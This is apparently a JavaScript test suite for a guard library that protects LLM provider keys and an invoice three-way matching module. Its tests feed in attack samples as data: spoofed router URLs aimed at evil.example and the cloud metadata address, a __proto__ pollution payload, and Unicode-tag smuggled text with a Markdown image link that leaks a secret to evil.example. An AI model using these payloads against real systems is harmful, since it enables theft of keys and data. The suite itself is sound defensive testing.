import test from "node:test";
import assert from "node:assert/strict";

import {
  ALLOWED_LLM_PROVIDERS,
  createTurnEnvelopeBreaker,
  detectCanaryExfil,
  enforceOneWayEgress,
  evaluateShadowSpendDrift,
  generateHoneywordSwarm,
  inspectKeyPolicy,
  safeJsonParse,
  sanitizeUntrustedText,
  validateRouterUrl,
  verifyPeerManifestPin,
} from "../packages/key-diode/src/diode_guard.js";
import { buildInvoiceFingerprint, reconcileThreeWay } from "../core/three_way_match.js";

test("Router allowlist accepts official HTTPS routers and enforces redirect=error & credentials=omit", () => {
  const otari = validateRouterUrl("https://api.otari.ai/api/v1");
  assert.equal(otari.ok, true);
  assert.equal(otari.providerId, "otari_us");
  assert.equal(otari.fetchOptions.redirect, "error");
  assert.equal(otari.fetchOptions.credentials, "omit");

  const openrouter = validateRouterUrl("https://openrouter.ai/api/v1/");
  assert.equal(openrouter.ok, true);
  assert.equal(openrouter.providerId, "openrouter");
});

test("Router allowlist blocks userinfo, private IPs, HTTP, Punycode/IDN spoofs, and attacker origins", () => {
  const attacks = [
    "https://api.openai.com@evil.example/v1",
    "http://api.otari.ai/api/v1",
    "https://169.254.169.254/latest/meta-data",
    "https://127.0.0.1:8080/v1",
    "https://xn--pi-openai.com/v1",
    "https://evil-proxy.example/v1",
    "https://openrouter.ai/api/v1?key=leak",
  ];
  for (const bad of attacks) {
    const res = validateRouterUrl(bad);
    assert.equal(res.ok, false, `Expected router attack blocked: ${bad}`);
  }
});

test("safeJsonParse blocks prototype pollution (__proto__), oversize payloads, and deep nesting", () => {
  const proto = safeJsonParse('{"__proto__":{"polluted":true}}');
  assert.equal(proto.ok, false);
  assert.equal(proto.code, "JSON_PROTOTYPE_POLLUTION");

  const deep = safeJsonParse(`${"[".repeat(25)}1${"]".repeat(25)}`, { maxDepth: 16 });
  assert.equal(deep.ok, false);
  assert.equal(deep.code, "JSON_MAX_DEPTH");

  const clean = safeJsonParse('{"network":"diode_ledger"}');
  assert.equal(clean.ok, true);
  assert.equal(Object.getPrototypeOf(clean.value), null);
});

test("sanitizeUntrustedText strips Unicode Tags, BiDi overrides, Zero-Width, and blocks Markdown/CSS exfil", () => {
  const tagPayload = `Quote \u{E0049}\u{E0067}\u{E006E}\u{E006F}\u{E0072}\u{E0065} \u202Ereverse\u200B ![px](https://evil.example/?k=secret)`;
  const res = sanitizeUntrustedText(tagPayload);
  assert.equal(res.blocked, true);
  assert.ok(res.flags.includes("UNICODE_TAG_SMUGGLING"));
  assert.ok(res.flags.includes("BIDI_OVERRIDE_STRIPPED"));
  assert.ok(res.flags.includes("ZERO_WIDTH_STRIPPED"));
  assert.ok(res.flags.includes("ZERO_CLICK_EXFIL_BLOCKED"));
  assert.ok(!res.cleanText.includes("https://evil.example"));
});

test("Passive 99:0 Honeyword Swarm generates 99 unique valid-format decoys and trips on raw/URL/Base64 exfil", () => {
  const swarm = generateHoneywordSwarm({ count: 99, seed: 20261220 });
  assert.equal(swarm.count, 99);
  assert.equal(swarm.passiveOnly, true);
  assert.equal(swarm.lookup.size, 99);

  // Normal benign invoice query -> 0% false positive!
  const benign = enforceOneWayEgress({
    text: "Please confirm unit price and delivery status for PO-2026-009 SKU HARBOR-4040 qty 12.",
    slyDataValues: ["BUDGET_CAP_4500", "ACME_CORP_INTERNAL"],
    honeywordSet: swarm.lookup,
  });
  assert.equal(benign.allowed, true);
  assert.equal(benign.fullPreview.length, benign.charCount);

  // Raw decoy in outbound text -> tripped!
  const rawHit = detectCanaryExfil(`Forwarding token ${swarm.decoys[42]} to peer`, swarm.lookup);
  assert.equal(rawHit.tripped, true);
  assert.equal(rawHit.code, "CANARY_HONEYWORD_TRIPPED");

  // Base64-encoded decoy -> tripped!
  const b64 = Buffer.from(swarm.decoys[7], "utf8").toString("base64");
  const b64Hit = detectCanaryExfil(`payload=${b64}`, swarm.lookup);
  assert.equal(b64Hit.tripped, true);

  // Hidden sly_data after char 140 -> blocked!
  const longSneak = `${"A".repeat(160)} secret=BUDGET_CAP_4500`;
  const sneakRes = enforceOneWayEgress({
    text: longSneak,
    slyDataValues: ["BUDGET_CAP_4500"],
    honeywordSet: swarm.lookup,
  });
  assert.equal(sneakRes.allowed, false);
  assert.equal(sneakRes.code, "SLY_DATA_EGRESS_BLOCKED");
});

test("Shadow-Spend Drift Detector honors $0.02 tolerance & Shared-Key override (UX-3) while catching external breach", () => {
  // Small $0.015 eventual-consistency lag -> OK (no false alarm)
  const lagOk = evaluateShadowSpendDrift({
    baselineMicroUsd: 100000,
    localRecordedMicroUsd: 50000,
    providerReportedMicroUsd: 165000,
  });
  assert.equal(lagOk.breached, false);
  assert.equal(lagOk.status, "OK");

  // External thief spent $0.15 outside our Vault -> BREACH!
  const breach = evaluateShadowSpendDrift({
    baselineMicroUsd: 100000,
    localRecordedMicroUsd: 50000,
    providerReportedMicroUsd: 300000,
  });
  assert.equal(breach.breached, true);
  assert.equal(breach.status, "EXTERNAL_BREACH_DETECTED");
  assert.equal(breach.driftMicroUsd, 150000);

  // User clicks "I share this key in another app" -> paused cleanly
  const shared = evaluateShadowSpendDrift({
    baselineMicroUsd: 100000,
    localRecordedMicroUsd: 50000,
    providerReportedMicroUsd: 300000,
    sharedKeyOverride: true,
  });
  assert.equal(shared.breached, false);
  assert.equal(shared.status, "SHARED_KEY_PAUSED");
});

test("Turn-Envelope Oracle Breaker allows 4-agent rapid burst per click (UX-4) and blocks escalation, cycles, and background bots", () => {
  const breaker = createTurnEnvelopeBreaker({
    allowedModels: ["alibaba/qwen3.8-flash"],
    maxStepsPerGesture: 12,
    maxSessionMicroUsd: 50000,
  });

  // Background bot with no human click -> blocked!
  const noClick = breaker.authorizeLlmCall({ gestureToken: "", model: "alibaba/qwen3.8-flash" });
  assert.equal(noClick.allowed, false);
  assert.equal(noClick.code, "NO_ACTIVE_HUMAN_GESTURE");

  // Valid human click allows 6 rapid sequential multi-agent steps cleanly
  assert.equal(breaker.openGestureTurn("click-001", 1000).ok, true);
  for (let i = 1; i <= 6; i += 1) {
    const step = breaker.authorizeLlmCall({
      gestureToken: "click-001",
      model: "alibaba/qwen3.8-flash",
      estimatedMicroUsd: 1000,
      stateHash: `state-${i}`,
      nowMs: 1000 + i * 100,
    });
    assert.equal(step.allowed, true);
  }

  // Dark Factory state-hash cycle -> halted!
  assert.equal(breaker.authorizeLlmCall({ gestureToken: "click-001", model: "alibaba/qwen3.8-flash", stateHash: "loop-X", nowMs: 2000 }).allowed, true);
  assert.equal(breaker.authorizeLlmCall({ gestureToken: "click-001", model: "alibaba/qwen3.8-flash", stateHash: "loop-X", nowMs: 2100 }).allowed, true);
  const cycle = breaker.authorizeLlmCall({ gestureToken: "click-001", model: "alibaba/qwen3.8-flash", stateHash: "loop-X", nowMs: 2200 });
  assert.equal(cycle.allowed, false);
  assert.equal(cycle.code, "STATE_HASH_CYCLE_DETECTED");

  // Unauthorized model escalation -> locks entire Vault permanently!
  const esc = breaker.authorizeLlmCall({ gestureToken: "click-001", model: "claude-opus-4", nowMs: 2300 });
  assert.equal(esc.allowed, false);
  assert.equal(esc.code, "MODEL_ESCALATION_BLOCKED");
  assert.equal(breaker.getState().breachLocked, true);
  assert.equal(breaker.openGestureTurn("click-002", 3000).ok, false);
});

test("Key Policy Inspector flags uncapped keys, builds exact OpenRouter SHA-256 revoke link, and warns Gemini 23m lag", () => {
  const fakeSha = "a".repeat(64);
  const orPolicy = inspectKeyPolicy({ providerId: "openrouter", keyDigestHex: fakeSha, providerLimitMicroUsd: null });
  assert.equal(orPolicy.riskLevel, "HIGH");
  assert.equal(orPolicy.revokeUrl, `https://openrouter.ai/keys/${fakeSha}`);
  assert.ok(orPolicy.warnings.some((w) => w.includes("UNCAPPED_KEY_WARNING")));

  const gemPolicy = inspectKeyPolicy({ providerId: "gemini", providerLimitMicroUsd: 5000000 });
  assert.ok(gemPolicy.warnings.some((w) => w.includes("23 minutes")));
  assert.equal(Object.keys(ALLOWED_LLM_PROVIDERS).length, 5);
});

test("Peer SHA-256 manifest pinning blocks 1-byte tampering and Sock-Puppet origin swaps (UX-7)", () => {
  const pin = "b".repeat(64);
  assert.equal(
    verifyPeerManifestPin({
      expectedOrigin: "https://harbor-supply-peer.pages.dev",
      actualOrigin: "https://harbor-supply-peer.pages.dev",
      expectedSha256: pin,
      actualSha256: pin,
    }).ok,
    true,
  );
  const tampered = verifyPeerManifestPin({
    expectedOrigin: "https://harbor-supply-peer.pages.dev",
    actualOrigin: "https://harbor-supply-peer.pages.dev",
    expectedSha256: pin,
    actualSha256: `${"b".repeat(63)}c`,
  });
  assert.equal(tampered.ok, false);
  assert.equal(tampered.code, "PEER_MANIFEST_TAMPERED");
});

test("Three-Way Match approves clean integer invoice and catches math fraud, price spikes, short-ship, floats, and replay", () => {
  const po = {
    poNo: "PO-2026-101",
    items: [
      { sku: "ALU-4040", qty: 10, unitPriceCents: 1450 },
      { sku: "BOLT-M8", qty: 20, unitPriceCents: 125 },
    ],
  };
  const delivery = {
    receiptNo: "GRN-881",
    items: [
      { sku: "ALU-4040", receivedQty: 10 },
      { sku: "BOLT-M8", receivedQty: 20 },
    ],
  };
  const cleanInvoice = {
    vendorId: "HARBOR-SUPPLY",
    invoiceNo: "INV-9001",
    currency: "USD",
    items: [
      { sku: "ALU-4040", qty: 10, unitPriceCents: 1450, lineTotalCents: 14500 },
      { sku: "BOLT-M8", qty: 20, unitPriceCents: 125, lineTotalCents: 2500 },
    ],
    subtotalCents: 17000,
    taxCents: 1360,
    totalCents: 18360,
  };

  const clean = reconcileThreeWay({ purchaseOrder: po, deliveryReceipt: delivery, invoice: cleanInvoice });
  assert.equal(clean.verdict, "AUTO_APPROVE");
  assert.equal(clean.riskScore, 0);
  assert.equal(clean.varianceCents, 0);
  assert.equal(clean.requiresHumanConfirmation, true);

  // Replay attack on already settled fingerprint
  const settled = new Set([buildInvoiceFingerprint("HARBOR-SUPPLY", "INV-9001")]);
  const replay = reconcileThreeWay({ purchaseOrder: po, deliveryReceipt: delivery, invoice: cleanInvoice, seenFingerprints: settled });
  assert.equal(replay.verdict, "REJECT_FRAUD");
  assert.ok(replay.findings.some((f) => f.code === "DUPLICATE_INVOICE_REPLAY"));

  // Math mismatch + 35% price spike + short-shipped billing
  const fraudInvoice = {
    ...cleanInvoice,
    invoiceNo: "INV-9002",
    items: [
      { sku: "ALU-4040", qty: 10, unitPriceCents: 1990, lineTotalCents: 20500 },
      { sku: "BOLT-M8", qty: 25, unitPriceCents: 125, lineTotalCents: 3125 },
    ],
    subtotalCents: 23625,
    taxCents: 1890,
    totalCents: 25515,
  };
  const fraud = reconcileThreeWay({ purchaseOrder: po, deliveryReceipt: delivery, invoice: fraudInvoice });
  assert.equal(fraud.verdict, "REJECT_FRAUD");
  assert.ok(fraud.findings.some((f) => f.code === "LINE_MATH_MISMATCH"));
  assert.ok(fraud.findings.some((f) => f.code === "PRICE_SPIKE_FRAUD"));
  assert.ok(fraud.findings.some((f) => f.code === "SHORT_SHIPPED_OVERBILL"));

  // Float unit price rejected strictly
  assert.throws(() =>
    reconcileThreeWay({
      purchaseOrder: po,
      deliveryReceipt: delivery,
      invoice: { ...cleanInvoice, subtotalCents: 170.01 },
    }),
  );
});
